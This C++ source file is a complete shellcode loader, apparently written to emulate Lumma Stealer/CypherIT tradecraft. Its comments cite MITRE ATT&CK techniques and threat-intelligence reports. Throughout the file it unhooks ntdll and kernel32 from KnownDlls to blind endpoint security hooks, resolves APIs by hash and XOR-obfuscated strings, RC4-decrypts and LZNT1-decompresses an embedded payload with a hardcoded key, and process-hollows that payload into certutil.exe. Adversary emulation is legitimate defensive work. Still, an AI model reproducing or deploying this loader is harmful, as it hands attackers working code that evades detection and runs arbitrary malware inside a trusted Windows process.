// References:
//  - https://new.dc414.org/wp-content/uploads/2011/01/Process-Hollowing.pdf
//  - https://github.com/ivkin25/Process-Hollowing

#include <stddef.h> // for offsetof macro
#include <al/al.hpp>    
#include "definitions.hpp"
#include "loadershellcode.hpp"
#include "rc4.hpp"
#include "util.hpp"

using namespace al;

NTSTATUS flush_text(hollow_context* ctx, HMODULE mod, void* view) {
    // Parse the size and RVA of module's .text section
    auto va = reinterpret_cast<uint8_t*>(view);
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(va + *(va + offsetof(IMAGE_DOS_HEADER, e_lfanew)));
    auto sections = IMAGE_FIRST_SECTION(nt);
    uint32_t text_rva = 0;
    uint32_t text_size = 0;
    for (auto i = 0; i < nt->FileHeader.NumberOfSections;  ++i) {
        if (0 == memcmp(sections[i].Name, ".text", 5)) {
            text_rva = sections[i].VirtualAddress;
            text_size = sections[i].SizeOfRawData;
            break;
        }
    }
    if (!text_rva) {
        return ERROR_PARSE_TEXT;
    }

    // Overwrite .text section with clean bytes
    uint8_t* hooked_text = reinterpret_cast<uint8_t*>(mod) + text_rva; 
    void* base = reinterpret_cast<void*>(hooked_text);
    unsigned long old;
    size_t region_size = text_size;
    NTSTATUS status = ctx->fp.fp_NtProtectVirtualMemory(
        NtCurrentProcess(),
        &base,
        &region_size,
        PAGE_READWRITE,
        &old
    );
    if (NT_ERROR(status)) {
        return status;
    }

    memcpy(hooked_text, va + text_rva, text_size);

    status = ctx->fp.fp_NtProtectVirtualMemory(
        NtCurrentProcess(),
        &base,
        &region_size,
        PAGE_EXECUTE_READ,
        &old
    );
    if (NT_ERROR(status)) {
        return status;
    }
    return STATUS_SUCCESS;
}

NTSTATUS flush_known_dlls(hollow_context* ctx) {
    // Resolve loaded ntdll which may be hooked
    ctx->fp.h_ntdll = GM(L"ntdll.dll", by_ror13);
    if (!ctx->fp.h_ntdll) {
        return FAIL_GET_NTDLL;
    }

    // Only resolve minimum needed to map a view of known_dll objects
    ctx->fp.fp_NtOpenSection = GP(ctx->fp.h_ntdll, NtOpenSection, by_ror13);
    if (!ctx->fp.fp_NtOpenSection) {
        return FAIL_GET_NTOPENSECTION;
    }

    ctx->fp.fp_NtMapViewOfSection = GP(ctx->fp.h_ntdll, NtMapViewOfSection, by_ror13);
    if (!ctx->fp.fp_NtMapViewOfSection) {
        return FAIL_GET_NTMAPVIEWOFSECTION;
    }

    UNICODE_STRING path; 
    RtlInitUnicodeString(&path, LR"(\KnownDlls\ntdll.dll)");
    OBJECT_ATTRIBUTES attrs;
    InitializeObjectAttributes(
        &attrs,
        &path,
        OBJ_CASE_INSENSITIVE,
        nullptr,
        nullptr
    );

    HANDLE section;
    NTSTATUS status = ctx->fp.fp_NtOpenSection(
        &section,
        SECTION_MAP_READ,
        &attrs
    );
    if (NT_ERROR(status)) {
        return status;
    }

    void* view = nullptr;
    size_t size = 0;
    status = ctx->fp.fp_NtMapViewOfSection(
        section,
        NtCurrentProcess(),
        &view,
        0,
        0,
        nullptr,
        &size,
        ViewShare,
        0,
        PAGE_READONLY
    );
    if (NT_ERROR(status)) {
        return status;
    }

    // Call NtProtectVirtualMemory from the view to avoid changing its own code permissions (RWX might be ok).
    ctx->fp.fp_NtProtectVirtualMemory = GP(static_cast<HMODULE>(view), NtProtectVirtualMemory, by_ror13);
    if (!ctx->fp.fp_NtProtectVirtualMemory) {
        return FAIL_GET_NTPROTECTVIRTUALMEMORY;
    }

    status = flush_text(ctx, ctx->fp.h_ntdll, view);
    if (NT_ERROR(status)) {
        return status;
    }

    ctx->fp.fp_NtClose = GP(ctx->fp.h_ntdll, NtClose, by_ror13);
    if (!ctx->fp.fp_NtClose) {
        return FAIL_GET_NTCLOSE;
    }

    ctx->fp.fp_NtUnmapViewOfSection = GP(ctx->fp.h_ntdll, NtUnmapViewOfSection, by_ror13);
    if (!ctx->fp.fp_NtUnmapViewOfSection) {
        return FAIL_GET_NTUNMAPVIEWOFSECTION;
    }

    // Use the unhooked NtProtectVirtualMemory directly from now on
    ctx->fp.fp_NtProtectVirtualMemory = GP(ctx->fp.h_ntdll, NtProtectVirtualMemory, by_ror13);
    if (!ctx->fp.fp_NtProtectVirtualMemory) {
        return FAIL_GET_NTPROTECTVIRTUALMEMORY;
    }

    status = ctx->fp.fp_NtUnmapViewOfSection(NtCurrentProcess(), view);
    if (NT_ERROR(status)) {
        return status;
    }

    status = ctx->fp.fp_NtClose(section);
    if (NT_ERROR(status)) {
        return status;
    }

    // Resolve loaded kernel32 which may be hooked
    ctx->fp.h_kernel32 = GM(L"kernel32.dll", by_ror13);
    if (!ctx->fp.h_kernel32) {
        return FAIL_GET_KERNEL32;
    }

    RtlInitUnicodeString(&path, LR"(\KnownDlls\kernel32.dll)");
    InitializeObjectAttributes(
        &attrs,
        &path,
        OBJ_CASE_INSENSITIVE,
        nullptr,
        nullptr
    );

    status = ctx->fp.fp_NtOpenSection(
        &section,
        SECTION_MAP_READ,
        &attrs
    );
    if (NT_ERROR(status)) {
        return status;
    }

    size = 0;
    status = ctx->fp.fp_NtMapViewOfSection(
        section,
        NtCurrentProcess(),
        &view,
        0,
        0,
        nullptr,
        &size,
        ViewShare,
        0,
        PAGE_READONLY
    );
    if (NT_ERROR(status)) {
        return status;
    }

    status = flush_text(ctx, ctx->fp.h_kernel32, view);
    if (NT_ERROR(status)) {
        return status;
    }

    status = ctx->fp.fp_NtUnmapViewOfSection(NtCurrentProcess(), view);
    if (NT_ERROR(status)) {
        return status;
    }

    status = ctx->fp.fp_NtClose(section);
    if (NT_ERROR(status)) {
        return status;
    }
    return STATUS_SUCCESS;
}

/*
 * FetchFunctions:
 *      About:
 *          Dynamically resolves Windows API functions for use throughout shellcode.
 *          Uses GetProcAddress for most APIs.
 *      MITRE ATT&CK Techniques:
 *          T1027.007: Obfuscated Files or Information: Dynamic API Resolution
 *      CTI:
 *          https://www.zscaler.com/blogs/security-research/frenchy-shellcode-wild
 */
DWORD FetchFunctions(func_pointers* fp) {
    fp->fp_GetProcAddress = GP(fp->h_kernel32, GetProcAddress, by_ror13);
    if (!fp->fp_GetProcAddress) {
        return FAIL_GET_GETPROCADDRESS;
    }

    fp->fp_NtCreateSection = reinterpret_cast<NtCreateSection_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtCreateSection"_xor));
    if (!fp->fp_NtCreateSection) {
        return FAIL_GET_NTCREATESECTION;
    }

    fp->fp_NtQueryInformationProcess = reinterpret_cast<NtQueryInformationProcess_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtQueryInformationProcess"_xor));
    if (!fp->fp_NtQueryInformationProcess) {
        return FAIL_GET_NTQUERYINFORMATIONPROCESS;
    }

    fp->fp_NtQueryInformationThread = reinterpret_cast<NtQueryInformationThread_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtQueryInformationThread"_xor));
    if (!fp->fp_NtQueryInformationThread) {
        return FAIL_GET_NTQUERYINFORMATIONTHREAD;
    }

    fp->fp_NtReadVirtualMemory = reinterpret_cast<NtReadVirtualMemory_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtReadVirtualMemory"_xor));
    if (!fp->fp_NtReadVirtualMemory) {
        return FAIL_GET_NTREADVIRTUALMEMORY;
    }

    fp->fp_NtWriteVirtualMemory = reinterpret_cast<NtWriteVirtualMemory_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtWriteVirtualMemory"_xor));
    if (!fp->fp_NtWriteVirtualMemory) {
        return FAIL_GET_NTWRITEVIRTUALMEMORY;
    }

    fp->fp_NtAllocateVirtualMemory = reinterpret_cast<NtAllocateVirtualMemory_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtAllocateVirtualMemory"_xor));
    if (!fp->fp_NtAllocateVirtualMemory) {
        return FAIL_GET_NTALLOCATEVIRTUALMEMORY;
    }

    fp->fp_NtSetInformationThread = reinterpret_cast<NtSetInformationThread_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtSetInformationThread"_xor));
    if (!fp->fp_NtSetInformationThread) {
        return FAIL_GET_NTSETINFORMATIONTHREAD;
    }

    fp->fp_NtResumeThread = reinterpret_cast<NtResumeThread_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtResumeThread"_xor));
    if (!fp->fp_NtResumeThread) {
        return FAIL_GET_NTRESUMETHREAD;
    }

    fp->fp_GetLastError = reinterpret_cast<GetLastError_t>(fp->fp_GetProcAddress(fp->h_kernel32, "GetLastError"_xor));
    if (!fp->fp_GetLastError) {
        return FAIL_GET_GETLASTERROR;
    }

    fp->fp_CreateProcessW = reinterpret_cast<CreateProcessW_t>(fp->fp_GetProcAddress(fp->h_kernel32, "CreateProcessW"_xor));
    if (!fp->fp_CreateProcessW) {
        return FAIL_GET_CREATEPROCESSW;
    }

    fp->fp_RtlNtStatusToDosError = reinterpret_cast<RtlNtStatusToDosError_t>(fp->fp_GetProcAddress(fp->h_ntdll, "RtlNtStatusToDosError"_xor));
    if (!(fp->fp_RtlNtStatusToDosError)) {
        return FAIL_GET_RtlNtStatusToDosError;
    }

    fp->fp_NtFreeVirtualMemory = reinterpret_cast<NtFreeVirtualMemory_t>(fp->fp_GetProcAddress(fp->h_ntdll, "NtFreeVirtualMemory"_xor));
    if (!fp->fp_NtFreeVirtualMemory) {
        return FAIL_GET_NtFreeVirtualMemory;
    }

    fp->fp_RtlDecompressFragment = reinterpret_cast<RtlDecompressFragment_t>(fp->fp_GetProcAddress(fp->h_ntdll, "RtlDecompressFragment"_xor));
    if (!fp->fp_RtlDecompressFragment) {
        return FAIL_GET_RTLDECOMPRESSFRAGMENT;
    }

    fp->fp_RtlGetCompressionWorkSpaceSize = reinterpret_cast<RtlGetCompressionWorkSpaceSize_t>(fp->fp_GetProcAddress(fp->h_ntdll, "RtlGetCompressionWorkSpaceSize"_xor));
    if (!fp->fp_RtlGetCompressionWorkSpaceSize) {
        return FAIL_GET_RTLGETCOMPRESSIONWORKSPACESIZE;
    }

    return ERROR_SUCCESS;
}

// Converts the section characteristics to the appropriate memory protections constant
DWORD GetMemProtections(DWORD characteristics) {
    DWORD executable = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
    DWORD readable = (characteristics & IMAGE_SCN_MEM_READ) != 0;
    DWORD writeable = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;

    DWORD protections;
    if (!executable && !readable && !writeable)
        protections = PAGE_NOACCESS;
    else if (!executable && !readable && writeable)
        protections = PAGE_WRITECOPY;
    else if (!executable && readable && !writeable)
        protections = PAGE_READONLY;
    else if (!executable && readable && writeable)
        protections = PAGE_READWRITE;
    else if (executable && !readable && !writeable)
        protections = PAGE_EXECUTE;
    else if (executable && !readable && writeable)
        protections = PAGE_EXECUTE_WRITECOPY;
    else if (executable && readable && !writeable)
        protections = PAGE_EXECUTE_READ;
    else if (executable && readable && writeable)
        protections = PAGE_EXECUTE_READWRITE;

    if (characteristics & IMAGE_SCN_MEM_NOT_CACHED) {
        protections |= PAGE_NOCACHE;
    }

    return protections;
}

// Returns a IMAGE_SECTION_HEADER pointer to the relocation section
PIMAGE_SECTION_HEADER FindRelocSection(PIMAGE_NT_HEADERS32 payload_nt_headers) {
    auto section = IMAGE_FIRST_SECTION32(payload_nt_headers);

    for (unsigned short i = 0; i < payload_nt_headers->FileHeader.NumberOfSections; ++i, ++section) {
        if (pi_strneq(".reloc", reinterpret_cast<char*>(section->Name), IMAGE_SIZEOF_SHORT_NAME)) {
            return section;
        }
    }

    return NULL;
}

uint32_t rva_to_raw32(PIMAGE_NT_HEADERS32 nt, uint32_t rva) {
    if (rva < nt->OptionalHeader.SizeOfHeaders) {
        return rva;
    }

    auto section = IMAGE_FIRST_SECTION32(nt);
    for (unsigned short i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        uint32_t start = section->VirtualAddress;
        uint32_t end = start + section->SizeOfRawData;

        if (rva >= start && rva < end) {
            return section->PointerToRawData + (rva - start);
        }
    }

    return 0;
}

// Performs relocations for process hollowing
DWORD PerformTargetRelocations(PBYTE payload_buf, int32_t delta, PIMAGE_NT_HEADERS32 payload_nt_headers) {
    PIMAGE_SECTION_HEADER relocation_section = FindRelocSection(payload_nt_headers);
    if (relocation_section == NULL) {
        return ERROR_NO_RELOC_SECTION_IN_PAYLOAD;
    }

    auto block = reinterpret_cast<PBASE_RELOCATION_BLOCK>(payload_buf + relocation_section->PointerToRawData);

    while (block->VirtualAdress) {
        DWORD count = (block->SizeOfBlock - sizeof(BASE_RELOCATION_BLOCK)) / sizeof(BASE_RELOCATION_ENTRY);

        // Block is a pointer to a block header so we just use pointer arithemetic to get to the entries
        auto relocation = reinterpret_cast<PBASE_RELOCATION_ENTRY>(block + 1);

        for (; count > 0; --count, ++relocation) {
            if (relocation->Type == IMAGE_REL_I386_ABSOLUTE) {
                continue;
            }

            uint32_t raw_offset = rva_to_raw32(payload_nt_headers, block->VirtualAdress + relocation->Offset);
            uint32_t* address = reinterpret_cast<uint32_t*>(payload_buf + raw_offset);
            *address += delta;
        }

        // The end of the list is the beginning of the next block
        block = reinterpret_cast<PBASE_RELOCATION_BLOCK>(relocation);
    }

    return ERROR_SUCCESS;
}

/*
 * PerformProcessHollowing:
 *      About:
 *          Performs process hollowing to execute the PE payload in
 *          C:\Windows\Syswow64\certutil.exe.
 *          Requires the PE and target process to both be 32-bit
 *          and to be the same subsystem. 
 *      MITRE ATT&CK Techniques:
 *          T1055.012: Process Injection: Process Hollowing
 *          T1106: Native API
 *      CTI:
 *          https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2025-05-19-IOCs-for-CypherIT-and-AutoIt-used-in-distribution-of-Lumma-Stealer.txt#L39
 *          https://www.crowdstrike.com/en-us/blog/lumma-stealer-with-cypherit-phishing-lure/
 *          https://research.checkpoint.com/2019/decypherit-all-eggs-in-one-basket/
 *          https://www.zscaler.com/blogs/security-research/frenchy-shellcode-wild
 *          https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha
 *          https://www.genians.co.kr/en/blog/threat_intelligence/lumma-infostealer
 */
 DWORD PerformProcessHollowing(hollow_context* hollow_ctx, LPVOID payload) {
    // Basic validation checks for payload PE
    PBYTE payload_buf = reinterpret_cast<PBYTE>(payload);
    const PIMAGE_DOS_HEADER payload_dos_header = reinterpret_cast<PIMAGE_DOS_HEADER>(payload_buf);
    if (payload_dos_header->e_magic != IMAGE_DOS_SIGNATURE) {
        return ERROR_INVALID_PAYLOAD_DOS_HEADER;
    }
    const PIMAGE_NT_HEADERS32 payload_nt_headers = reinterpret_cast<PIMAGE_NT_HEADERS32>(payload_buf + payload_dos_header->e_lfanew);
    if (payload_nt_headers->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR32_MAGIC) {
        return ERROR_WRONG_PAYLOAD_ARCH;
    }

    // Create suspended target process
    STARTUPINFOW startup_info;
    pi_memset(&startup_info, 0, sizeof(startup_info));
    startup_info.cb = sizeof(startup_info);
    if (!hollow_ctx->fp.fp_CreateProcessW(
        L"C:\\Windows\\Syswow64\\certutil.exe"_xor,
        nullptr,
        nullptr,
        nullptr,
        false,
        CREATE_SUSPENDED | DETACHED_PROCESS | CREATE_NO_WINDOW, // 0x0800000C
        nullptr,
        nullptr,
        &startup_info,
        &(hollow_ctx->target_process_info)
    )) {
        return hollow_ctx->fp.fp_GetLastError();
    }

    // Check that the target process is actually 32-bit running in WOW64 - https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess
    ULONG_PTR wow64_info = 0;
    NTSTATUS n_result = hollow_ctx->fp.fp_NtQueryInformationProcess(
        hollow_ctx->target_process_info.hProcess,
        ProcessWow64Information,
        &wow64_info,
        sizeof(wow64_info),
        NULL
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    } else if (!wow64_info) {
        return ERROR_TARGET_NOT_WOW64;
    }

    // Get target thread WOW64 context
    hollow_ctx->target_thread_ctx.ContextFlags = WOW64_CONTEXT_ALL;
    n_result = hollow_ctx->fp.fp_NtQueryInformationThread(
        hollow_ctx->target_process_info.hThread,
        ThreadWow64Context,
        reinterpret_cast<PVOID>(&(hollow_ctx->target_thread_ctx)),
        sizeof(hollow_ctx->target_thread_ctx),
        NULL
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }

    // Get PEB for 32-bit target process
    size_t read_count = 0;
    n_result = hollow_ctx->fp.fp_NtReadVirtualMemory(
        hollow_ctx->target_process_info.hProcess,
        reinterpret_cast<PVOID>(hollow_ctx->target_thread_ctx.Ebx),
        &(hollow_ctx->target_peb),
        sizeof(PEB32),
        &read_count
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    } else if (sizeof(PEB32) != read_count) {
        return ERROR_READ_PEB;
    }

    // Make sure payload and target PEs are the same subsystem
    if (payload_nt_headers->OptionalHeader.Subsystem != hollow_ctx->target_peb.ImageSubsystem) {
        return ERROR_SUBSYSTEM_MISMATCH;
    }

    // Unmap target image
    n_result = hollow_ctx->fp.fp_NtUnmapViewOfSection(
        hollow_ctx->target_process_info.hProcess,
        reinterpret_cast<void*>(hollow_ctx->target_peb.ImageBaseAddress)
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }

    HANDLE shared_section;
    LARGE_INTEGER shared_size{
        .QuadPart = payload_nt_headers->OptionalHeader.SizeOfImage
    };
    n_result = hollow_ctx->fp.fp_NtCreateSection(
        &shared_section,
        SECTION_ALL_ACCESS,
        nullptr,
        &shared_size,
        PAGE_EXECUTE_READWRITE,
        SEC_COMMIT,
        nullptr
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }

    void* local_view = nullptr;
    size_t local_size = 0;
    n_result = hollow_ctx->fp.fp_NtMapViewOfSection(
        shared_section,
        NtCurrentProcess(),
        &local_view,
        0,
        0,
        nullptr,
        &local_size,
        ViewShare,
        0,
        PAGE_READWRITE
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }

    // Copy PE headers into local view first
    memcpy(local_view, payload_buf, payload_nt_headers->OptionalHeader.SizeOfHeaders);

    // Map each PE section into the VA space of the local view
    auto section = IMAGE_FIRST_SECTION32(payload_nt_headers);
    for (unsigned short i = 0; i < payload_nt_headers->FileHeader.NumberOfSections; ++i, ++section) {
        if (section->SizeOfRawData == 0) {
            continue;
        }

        void* local_section_dest = reinterpret_cast<void*>(reinterpret_cast<uint8_t*>(local_view) + section->VirtualAddress);
        void* source_raw_data = reinterpret_cast<void*>(payload_buf + section->PointerToRawData);

        memcpy(local_section_dest, source_raw_data, section->SizeOfRawData);
    }

    void* remote_view = reinterpret_cast<void*>(hollow_ctx->target_peb.ImageBaseAddress);
    size_t remote_size = 0; 
    n_result = hollow_ctx->fp.fp_NtMapViewOfSection(
        shared_section,
        hollow_ctx->target_process_info.hProcess,
        &remote_view,
        0,
        0,
        nullptr,
        &remote_size,
        ViewShare,
        0,
        PAGE_EXECUTE_READWRITE
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }

    // Sync native 64-bit PEB to avoid native loader access violation (c0000005)
    PROCESS_BASIC_INFORMATION pbi;
    pi_memset(&pbi, 0, sizeof(pbi));
    ULONG return_len = 0;
    n_result = hollow_ctx->fp.fp_NtQueryInformationProcess(
        hollow_ctx->target_process_info.hProcess,
        ProcessBasicInformation,
        &pbi,
        sizeof(pbi),
        &return_len
    );
    if (NT_SUCCESS(n_result)) {
        PVOID remote_64bit_image_base_ptr = reinterpret_cast<PVOID>(reinterpret_cast<uint8_t*>(pbi.PebBaseAddress) + 0x10);
        ULONG64 updated_base = reinterpret_cast<ULONG64>(remote_view);
        hollow_ctx->fp.fp_NtWriteVirtualMemory(
            hollow_ctx->target_process_info.hProcess,
            remote_64bit_image_base_ptr,
            &updated_base,
            sizeof(updated_base),
            NULL
        );
    }

    // Fix header memory protections
    ULONG old_perm;
    SIZE_T prot_size = payload_nt_headers->OptionalHeader.SizeOfHeaders;
    PVOID header_view = remote_view;
    n_result = hollow_ctx->fp.fp_NtProtectVirtualMemory(
        hollow_ctx->target_process_info.hProcess,
        &header_view,
        &prot_size,
        PAGE_READONLY,
        &old_perm
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result); 
    }

    // Set target section permissions
    section = IMAGE_FIRST_SECTION32(payload_nt_headers);
    for (unsigned short i = 0; i < payload_nt_headers->FileHeader.NumberOfSections; ++i, ++section) {
        DWORD prot = GetMemProtections(section->Characteristics);
        void* target_addr = reinterpret_cast<void*>(reinterpret_cast<uint8_t*>(remote_view) + section->VirtualAddress);
        size_t target_size = section->Misc.VirtualSize;
        n_result = hollow_ctx->fp.fp_NtProtectVirtualMemory(
            hollow_ctx->target_process_info.hProcess,
            &target_addr,
            &target_size,
            prot,
            &old_perm
        );
        if (!NT_SUCCESS(n_result)) {
            return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result); 
        }
    }

    // Set new entry point for target thread context
    hollow_ctx->target_thread_ctx.Eax = reinterpret_cast<uint32_t>(reinterpret_cast<uint8_t*>(remote_view) + payload_nt_headers->OptionalHeader.AddressOfEntryPoint);
    n_result = hollow_ctx->fp.fp_NtSetInformationThread(
        hollow_ctx->target_process_info.hThread,
        ThreadWow64Context,
        reinterpret_cast<void*>(&(hollow_ctx->target_thread_ctx)),
        sizeof(hollow_ctx->target_thread_ctx)
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result); 
    }

    // Resume target process main thread
    return (DWORD)hollow_ctx->fp.fp_NtResumeThread(hollow_ctx->target_process_info.hThread, nullptr);
}

/*
 * DecryptAndDecompressPayload:
 *      About:
 *          RC4-decrypts and LZNT1-decompresses the compressed payload to use it for process hollowing.
 *          Assumes decompressed_buf is large enough to hold the original payload.
 *      MITRE ATT&CK Techniques:
 *          T1140: Deobfuscate/Decode Files or Information
 *          T1027.015: Obfuscated Files or Information: Compression
 *          T1106: Native API
 *          T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
 *          T1027.009: Obfuscated Files or Information: Embedded Payloads
 *      CTI:
 *          https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2025-05-19-IOCs-for-CypherIT-and-AutoIt-used-in-distribution-of-Lumma-Stealer.txt#L39
 *          https://www.crowdstrike.com/en-us/blog/lumma-stealer-with-cypherit-phishing-lure/
 *          https://www.bitdefender.com/en-us/blog/labs/lummastealer-second-life-castleloader
 *          https://security.googlecloudcommunity.com/community-blog-42/finding-malware-unveiling-lummac-v2-with-google-security-operations-part-1-3976
 *          https://research.checkpoint.com/2019/decypherit-all-eggs-in-one-basket/
 */
DWORD DecryptAndDecompressPayload(hollow_context* hollow_ctx, LPVOID compressed_payload, DWORD compressed_payload_size, LPVOID decompressed_buf, DWORD original_payload_size) {
    // RC4-decrypt compressed payload
    unsigned char key[] = {0x1a,0x79,0xc1,0x43,0xd0,0xee,0x36,0x96,0xce,0xc4,0xb1,0x8a,0xf8,0xaf,0x8a,0x4f,0xd7,0x98,0xbd,0x29,0xfb,0xa7,0x0a,0x39,0x0d,0x5f,0xc6,0xbb,0xf2,0x3b,0x0b,0x9d};
    RC4CryptInPlace(reinterpret_cast<unsigned char*>(compressed_payload), compressed_payload_size, key, sizeof(key));

    // Calculate and create decompression workspace buffer
    ULONG buf_workspace_size;
    ULONG frag_workspace_size; // unused
    NTSTATUS n_result = hollow_ctx->fp.fp_RtlGetCompressionWorkSpaceSize(
        COMPRESSION_FORMAT_LZNT1,
        &buf_workspace_size,
        &frag_workspace_size
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }
    PVOID workspace_buf = NULL;
    SIZE_T buf_workspace_size_t = static_cast<SIZE_T>(buf_workspace_size); 
    n_result = hollow_ctx->fp.fp_NtAllocateVirtualMemory(
        NtCurrentProcess(),
        &workspace_buf,
        0,
        &buf_workspace_size_t,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE
    );
    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }
    
    // Decompress
    DWORD final_size = 0;
    n_result = hollow_ctx->fp.fp_RtlDecompressFragment(
        COMPRESSION_FORMAT_LZNT1,
        reinterpret_cast<PUCHAR>(decompressed_buf),
        original_payload_size,
        reinterpret_cast<PUCHAR>(compressed_payload),
        compressed_payload_size,
        0,
        &final_size,
        workspace_buf
    );
    
    // Free memory before returning
    SIZE_T free_size = 0;
    NTSTATUS n_free_result = hollow_ctx->fp.fp_NtFreeVirtualMemory(
        NtCurrentProcess(),
        &workspace_buf,
        &free_size,
        MEM_RELEASE
    );

    if (!NT_SUCCESS(n_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_result);
    }
    else if (final_size != original_payload_size) {
        return ERROR_DECOMPRESS_SIZE_MISMATCH;
    }

    if (!NT_SUCCESS(n_free_result)) {
        return hollow_ctx->fp.fp_RtlNtStatusToDosError(n_free_result);
    }

    return ERROR_SUCCESS;
}

/*
 * entry:
 *      About:
 *          Main shellcode entry point. Performs process hollowing into certutil.exe (32-bit)
 *          using the specified LZNT1-compressed and RC4-encrypted payload.
 *      MITRE ATT&CK Techniques:
 *          T1055.012: Process Injection: Process Hollowing
 *          T1106: Native API
 *          T1027.007: Obfuscated Files or Information: Dynamic API Resolution
 *          T1140: Deobfuscate/Decode Files or Information
 *          T1027.015: Obfuscated Files or Information: Compression
 *          T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
 *          T1027.009: Obfuscated Files or Information: Embedded Payloads
 *      CTI:
 *          https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2025-05-19-IOCs-for-CypherIT-and-AutoIt-used-in-distribution-of-Lumma-Stealer.txt#L39
 *          https://www.crowdstrike.com/en-us/blog/lumma-stealer-with-cypherit-phishing-lure/
 *          https://research.checkpoint.com/2019/decypherit-all-eggs-in-one-basket/
 *          https://www.zscaler.com/blogs/security-research/frenchy-shellcode-wild
 *          https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha
 *          https://www.genians.co.kr/en/blog/threat_intelligence/lumma-infostealer
 *          https://www.bitdefender.com/en-us/blog/labs/lummastealer-second-life-castleloader
 *          https://security.googlecloudcommunity.com/community-blog-42/finding-malware-unveiling-lummac-v2-with-google-security-operations-part-1-3976
 */
#ifdef LOADER_DEBUG
#include <payload.hpp>

extern "C"
unsigned long entry() {
    auto decompressed_buf = reinterpret_cast<void*>(const_cast<uint8_t*>(embedded::payload));
    auto payload_size = sizeof(embedded::payload);
#else
extern "C"
unsigned long entry(LPVOID compressed_payload, DWORD compressed_payload_size, LPVOID decompressed_buf, DWORD original_payload_size) {
#endif
    hollow_context hollow_ctx;
    pi_memset(&hollow_ctx, 0, sizeof(hollow_ctx));
    
    NTSTATUS status = flush_known_dlls(&hollow_ctx);
    if (NT_ERROR(status)) {
        return status;
    }

    DWORD result = FetchFunctions(&(hollow_ctx.fp));
    if (result != ERROR_SUCCESS) {
        return result;
    }

#ifndef LOADER_DEBUG
    // Decrypt and decompress payload
    result = DecryptAndDecompressPayload(&hollow_ctx, compressed_payload, compressed_payload_size, decompressed_buf, original_payload_size);
    if (result != ERROR_SUCCESS) {
        return result;
    }
#endif

    return PerformProcessHollowing(&hollow_ctx, decompressed_buf);
}
